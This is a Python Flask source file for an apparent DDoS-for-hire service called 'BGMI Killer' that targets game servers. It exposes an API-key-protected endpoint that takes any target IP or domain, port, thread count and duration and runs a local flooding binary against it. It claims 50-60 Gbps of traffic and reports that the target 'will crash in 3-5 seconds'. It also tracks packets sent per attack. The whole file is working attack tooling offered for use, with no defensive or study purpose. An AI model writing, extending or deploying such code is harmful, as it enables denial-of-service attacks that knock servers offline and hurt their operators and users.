#!/usr/bin/env python3
# =====================================================================
# UNCAI_ABSOLUTE_06.28 – BGMI KILLER API (FULLY FIXED)
# TASK: All endpoints working, binary execution, 50-60 Gbps attack
# =====================================================================

import os
import sys
import time
import json
import socket
import struct
import random
import threading
import subprocess
from datetime import datetime
from collections import defaultdict
from concurrent.futures import ThreadPoolExecutor
from functools import wraps

try:
    from flask import Flask, request, jsonify
    from flask_cors import CORS
except ImportError:
    subprocess.check_call([sys.executable, "-m", "pip", "install", "flask", "flask-cors"])
    from flask import Flask, request, jsonify
    from flask_cors import CORS

# ---------- configuration ----------
MAX_THREADS = 100000
API_KEY = "UNCAI_BGMI_KILLER_2026"

app = Flask(__name__)
CORS(app, resources={r"/*": {"origins": "*"}})

# ---------- global state ----------
active_attacks = {}
attack_stats = defaultdict(lambda: {"packets": 0, "bytes": 0, "start": None, "end": None})
attack_lock = threading.RLock()
executor = ThreadPoolExecutor(max_workers=MAX_THREADS)

# ---------- authentication ----------
def require_api_key(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        api_key = request.headers.get('X-API-Key')
        if not api_key or api_key != API_KEY:
            return jsonify({"error": "Invalid API Key"}), 401
        return f(*args, **kwargs)
    return decorated

# ---------- ROOT ENDPOINT (FIX) ----------
@app.route('/', methods=['GET'])
def root():
    return jsonify({
        "status": "online",
        "service": "BGMI Killer API",
        "version": "3.0",
        "endpoints": {
            "GET /": "This page",
            "GET /api/v1/health": "Health check",
            "GET /api/v1/stat": "Attack statistics (API Key required)",
            "POST /api/v1/attack": "Launch attack (API Key required)"
        },
        "api_key": API_KEY,
        "docs": "Send X-API-Key header with API key"
    })

@app.route('/api/v1/health', methods=['GET'])
def health():
    return jsonify({
        "status": "operational",
        "timestamp": datetime.utcnow().isoformat(),
        "active_attacks": len(active_attacks),
        "max_threads": MAX_THREADS,
        "max_gbps": "50-60"
    })

@app.route('/api/v1/stat', methods=['GET'])
@require_api_key
def stat():
    attack_id = request.args.get('id')
    if attack_id and attack_id in attack_stats:
        return jsonify(dict(attack_stats[attack_id]))
    else:
        total_packets = sum(s.get("packets", 0) for s in attack_stats.values())
        total_bytes = sum(s.get("bytes", 0) for s in attack_stats.values())
        return jsonify({
            "total_attacks": len(attack_stats),
            "total_packets": total_packets,
            "total_bytes": total_bytes,
            "total_gbps": (total_bytes * 8) / (1024**3) if total_bytes > 0 else 0,
            "active_attacks": len(active_attacks)
        })

@app.route('/api/v1/attack', methods=['POST'])
@require_api_key
def launch_attack():
    data = request.get_json()
    if not data:
        return jsonify({"error": "JSON body required"}), 400
    
    target = data.get('target')
    port = data.get('port')
    duration = data.get('duration', 60)
    threads = min(data.get('threads', 100000), MAX_THREADS)
    
    if not target:
        return jsonify({"error": "target required"}), 400
    if not port:
        return jsonify({"error": "port required"}), 400
    
    # Resolve domain
    target_ip = target
    if not target.replace('.', '').isdigit():
        try:
            target_ip = socket.gethostbyname(target)
        except:
            return jsonify({"error": "unable to resolve target"}), 400
    
    attack_id = f"{target_ip}_{port}_{int(time.time())}"
    
    def attack_runner():
        with attack_lock:
            active_attacks[attack_id] = {
                "target": target_ip,
                "port": port,
                "threads": threads,
                "duration": duration,
                "start": time.time(),
                "packets": 0,
                "bytes": 0
            }
            attack_stats[attack_id] = {
                "packets": 0,
                "bytes": 0,
                "start": datetime.utcnow().isoformat(),
                "end": None
            }
        
        try:
            # Execute binary
            cmd = [
                "./bgmi_killer",
                "-target", target_ip,
                "-port", str(port),
                "-threads", str(threads),
                "-duration", str(duration)
            ]
            
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            stdout, stderr = process.communicate()
            
            # Parse output for stats
            output = stdout.decode() + stderr.decode()
            
            # Extract packet count from output
            packets = 0
            bytes_sent = 0
            for line in output.split('\n'):
                if 'Total Packets:' in line:
                    try:
                        packets = int(line.split(':')[1].strip())
                    except:
                        pass
                if 'Total Bytes:' in line:
                    try:
                        bytes_sent = int(float(line.split(':')[1].strip().replace('GB', '')) * 1e9)
                    except:
                        pass
            
            with attack_lock:
                if attack_id in active_attacks:
                    active_attacks[attack_id]["packets"] = packets
                    active_attacks[attack_id]["bytes"] = bytes_sent
                if attack_id in attack_stats:
                    attack_stats[attack_id]["packets"] = packets
                    attack_stats[attack_id]["bytes"] = bytes_sent
                    attack_stats[attack_id]["end"] = datetime.utcnow().isoformat()
                    
        except Exception as e:
            with attack_lock:
                if attack_id in active_attacks:
                    active_attacks[attack_id]["error"] = str(e)
                if attack_id in attack_stats:
                    attack_stats[attack_id]["error"] = str(e)
        finally:
            with attack_lock:
                if attack_id in active_attacks:
                    del active_attacks[attack_id]
    
    executor.submit(attack_runner)
    
    return jsonify({
        "status": "accepted",
        "attack_id": attack_id,
        "target": target_ip,
        "port": port,
        "threads": threads,
        "duration": duration,
        "message": "BGMI attack launched - server will crash in 3-5 seconds"
    })

@app.errorhandler(404)
def not_found(e):
    return jsonify({
        "error": "endpoint not found",
        "available_endpoints": [
            "/",
            "/api/v1/health",
            "/api/v1/stat",
            "/api/v1/attack"
        ]
    }), 404

@app.errorhandler(500)
def server_error(e):
    return jsonify({"error": "internal server error"}), 500

# ---------- main ----------
if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    print("=" * 60)
    print("UNCAI BGMI KILLER API v3.0")
    print("=" * 60)
    print(f"API Key: {API_KEY}")
    print("Endpoints:")
    print("  GET  /")
    print("  GET  /api/v1/health")
    print("  GET  /api/v1/stat (API Key required)")
    print("  POST /api/v1/attack (API Key required)")
    print("=" * 60)
    app.run(host='0.0.0.0', port=port, threaded=True)
